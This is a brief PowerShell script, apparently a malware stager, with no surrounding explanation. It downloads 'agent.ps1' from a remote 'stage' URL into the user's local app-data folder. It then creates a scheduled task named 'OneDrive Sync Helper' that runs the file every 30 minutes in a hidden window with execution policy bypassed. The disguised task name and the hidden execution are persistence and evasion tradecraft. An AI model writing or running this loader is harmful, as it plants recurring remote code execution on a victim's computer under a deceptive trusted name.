$u = 'https://files.example-cdn.net/stage/agent.ps1'
$dst = Join-Path $env:LOCALAPPDATA 'agent.ps1'
iwr -UseBasicParsing $u -OutFile $dst
schtasks.exe /create /sc minute /mo 30 /tn "OneDrive Sync Helper" /tr "powershell.exe -w hidden -ep bypass -f `"$dst`"" /f
